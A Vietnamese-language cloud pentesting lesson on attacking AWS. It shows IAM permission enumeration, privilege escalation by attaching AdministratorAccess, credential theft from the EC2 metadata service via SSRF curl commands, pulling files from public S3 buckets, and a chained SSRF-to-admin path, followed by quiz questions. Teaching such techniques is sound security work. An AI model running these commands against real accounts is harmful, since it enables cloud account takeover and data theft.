# 2. AWS

<div class="muc-tieu">

**Sau bài này bạn sẽ:** biết liệt kê quyền trên AWS, nhận ra các đường IAM privesc kinh điển, khai thác S3 cấu hình sai và metadata SSRF.

</div>

## Bước 0 — Có credential rồi làm gì

Giả sử bạn có một access key (rò rỉ từ git/metadata/S3). Việc đầu tiên: *xem mình là ai và quyền gì*.

```bash
aws sts get-caller-identity           # tôi là ai (ARN, account id)
aws iam get-account-authorization-details   # nếu đủ quyền: toàn bộ IAM
```

## Liệt kê quyền (enumeration)

```bash
# liệt kê user, role, policy nếu có quyền
aws iam list-users; aws iam list-roles
aws iam list-attached-user-policies --user-name <u>
# dùng công cụ tự liệt kê quyền hiệu quả:
#   enumerate-iam, pacu (run iam__enum_permissions), ScoutSuite (audit toàn account)
```

Mục tiêu: dựng bản đồ "tôi có thể gọi API nào" → từ đó tìm đường nâng quyền.

## IAM privilege escalation

Rhino Security đã phân loại ~20 đường IAM privesc kinh điển. Nguyên lý chung: **một quyền tưởng hẹp lại cho phép tự cấp quyền rộng hơn.** Vài ví dụ:

| Quyền bạn có | Lạm dụng |
| --- | --- |
| `iam:CreateAccessKey` trên user khác | Tạo key cho một admin → thành admin |
| `iam:AttachUserPolicy` | Tự gắn `AdministratorAccess` cho mình |
| `iam:PassRole` + `ec2:RunInstances` | Chạy EC2 với role quyền cao, lấy credential role đó |
| `lambda:CreateFunction` + `iam:PassRole` | Tạo Lambda chạy với role cao |
| `iam:CreatePolicyVersion` | Tạo phiên bản policy mới mở rộng quyền |

```bash
# ví dụ: tự gắn quyền admin (nếu có iam:AttachUserPolicy)
aws iam attach-user-policy --user-name me \
  --policy-arn arn:aws:iam::aws:policy/AdministratorAccess
```

Công cụ **Pacu** tự dò các đường này (`iam__privesc_scan`).

## Metadata SSRF (từ web → cloud)

Nếu bạn có SSRF trên một app chạy trên EC2 (xem [nền tảng](/cloud/nen-tang#hiểu-metadata-service-điểm-yếu-đặc-trưng)):

```bash
# IMDSv1 (cũ, dễ bị SSRF):
curl http://169.254.169.254/latest/meta-data/iam/security-credentials/
curl http://169.254.169.254/latest/meta-data/iam/security-credentials/<RoleName>
# → trả về AccessKeyId, SecretAccessKey, Token tạm
```

Xuất credential ra rồi dùng với `aws` cli:

```bash
export AWS_ACCESS_KEY_ID=... AWS_SECRET_ACCESS_KEY=... AWS_SESSION_TOKEN=...
aws sts get-caller-identity
```

## S3 buckets

```bash
# bucket public (không cần credential):
aws s3 ls s3://<bucket> --no-sign-request
aws s3 cp s3://<bucket>/secret.txt . --no-sign-request
# với credential:
aws s3 ls; aws s3 ls s3://<bucket> --recursive
```

S3 public/cấu hình sai là nguồn rò rỉ dữ liệu *và* credential kinh điển (file config, backup).

## Ví dụ: chuỗi từ SSRF tới admin

```
Web app trên EC2 có SSRF
 → curl metadata → credential của role EC2
  → aws sts get-caller-identity (xem quyền)
   → role có iam:AttachUserPolicy → tự gắn AdministratorAccess
    → kiểm soát account
```

Đây là lý do metadata SSRF + IAM privesc thường đi cùng nhau trong report.

## Tự kiểm tra

<div class="mcq">
<p class="mcq-q">1. Có một access key lạ, việc đầu tiên nên làm?</p>
<ul class="mcq-opts">
<li>Xóa tất cả tài nguyên</li>
<li data-correct="true"><code>aws sts get-caller-identity</code> rồi liệt kê quyền — xem mình là ai, làm được gì</li>
<li>Tạo 100 EC2</li>
<li>Đổi mật khẩu root account</li>
</ul>
<div class="mcq-exp">

Luôn xác định danh tính + quyền trước; từ đó mới dựng được đường nâng quyền (giống `whoami`/`id` on-prem).

</div>
</div>

<div class="mcq">
<p class="mcq-q">2. Nguyên lý chung của IAM privilege escalation trên AWS?</p>
<ul class="mcq-opts">
<li>Khai thác lỗ hổng hypervisor</li>
<li data-correct="true">Một quyền tưởng hẹp cho phép tự cấp quyền rộng hơn (vd AttachUserPolicy, PassRole)</li>
<li>Bẻ khóa mã hóa S3</li>
<li>Đoán mật khẩu root</li>
</ul>
<div class="mcq-exp">

Rhino phân loại ~20 đường như vậy; Pacu tự dò. Gốc rễ là IAM cấp quyền quá rộng.

</div>
</div>

<div class="mcq">
<p class="mcq-q">3. Biện pháp chính chống metadata SSRF trên EC2?</p>
<ul class="mcq-opts">
<li>Tắt EC2</li>
<li data-correct="true">Dùng IMDSv2 (yêu cầu token, chống SSRF đơn giản)</li>
<li>Đổi IP máy</li>
<li>Mã hóa ổ đĩa</li>
</ul>
<div class="mcq-exp">

IMDSv2 buộc một bước lấy token (PUT) trước khi đọc metadata, mà SSRF kiểu GET đơn giản không làm được.

</div>
</div>

→ Tiếp theo: [3. Azure / Entra ID](/cloud/azure)
